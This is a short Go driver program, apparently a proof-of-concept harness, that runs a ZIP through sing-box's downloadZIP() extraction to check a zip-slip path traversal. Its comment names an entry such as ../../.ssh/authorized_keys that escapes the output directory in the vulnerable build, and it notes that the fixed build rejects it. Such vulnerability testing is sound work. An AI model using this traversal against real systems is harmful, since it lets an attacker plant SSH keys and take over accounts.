package main

import (
	"fmt"
	"os"

	"singzipline/clashapi"
)

// exploit <zip-path> <external-ui-output-dir>
//
// Feeds a ZIP through the real sing-box downloadZIP() extraction path. In the
// vulnerable build a ZIP entry such as ../../.ssh/authorized_keys escapes the
// output directory; in the fixed build filepath.IsLocal() rejects it.
func main() {
	if len(os.Args) != 3 {
		fmt.Fprintln(os.Stderr, "usage: exploit <zip> <output-dir>")
		os.Exit(64)
	}
	f, err := os.Open(os.Args[1])
	if err != nil {
		fmt.Fprintln(os.Stderr, "open zip:", err)
		os.Exit(1)
	}
	defer f.Close()
	if err := clashapi.RunExploit(f, os.Args[2]); err != nil {
		fmt.Println("extraction returned error:", err)
		os.Exit(2)
	}
	fmt.Println("extraction completed without error")
}
